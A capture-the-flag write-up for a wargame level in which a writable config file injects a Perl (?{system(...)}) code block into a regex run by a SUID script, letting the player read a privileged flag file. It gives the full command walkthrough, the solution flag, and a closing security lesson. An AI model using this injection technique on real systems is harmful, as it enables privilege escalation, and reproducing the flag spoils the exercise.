# level06 — Perl regex code execution (use re 'eval')

## Flag
wizelohxamaiuiia2uinaes4a

## Context
- /opt/snowcrash/level06/raven is a SUID binary (-r-sr-x--- flag06 raven) that
  runs the Perl script raven.pl as flag06.
- raven.pl loads /etc/raven/raven.conf and overrides %CONFIG for existing keys,
  including loglevel_pattern and log_dir (load_config, lines 99-103).
- raven.pl has `use re 'eval';` (line 15), which allows code blocks (?{...})
  inside a regex built from a variable. On each log line it runs
  $line =~ /$pattern/ (line 282), where $pattern = $CONFIG{loglevel_pattern}.
- /etc/raven/raven.conf is writable by us (group raven). The /var/run/raven.conf
  from the header comment is a decoy: the code only ever reads /etc/raven/raven.conf.

## Walkthrough
id                                       # we are in group raven
cat /opt/snowcrash/level06/raven.pl      # key: use re 'eval' (15), $line =~ /$pattern/ (282)
ls -la /opt/snowcrash/level06/ /etc/raven/

# 1. a log dir + one line, so the per-line match actually runs
#    (no eligible file -> early exit; empty file -> loop never matches)
mkdir -p /tmp/ravenlogs
echo "INFO: hello" > /tmp/ravenlogs/app.log

# 2. malicious config: hijack log_dir, and put Perl code in loglevel_pattern via (?{...})
cat > /etc/raven/raven.conf << 'EOF'
log_dir=/tmp/ravenlogs
loglevel_pattern=(?{system("cat /home/flag06/.flag > /tmp/flag06.txt; chmod 666 /tmp/flag06.txt")})
EOF

# 3. trigger: run the SUID binary (it executes raven.pl as flag06)
/opt/snowcrash/level06/raven

# 4. read the flag
cat /tmp/flag06.txt
# -> wizelohxamaiuiia2uinaes4a

ssh level07@localhost -p 4242

## Security lesson
Never compile a regex from untrusted input while `use re 'eval'` is active:
a (?{...}) block runs arbitrary Perl during matching. Perl blocks this for
variable patterns by default to prevent injection; this script re-enabled it.
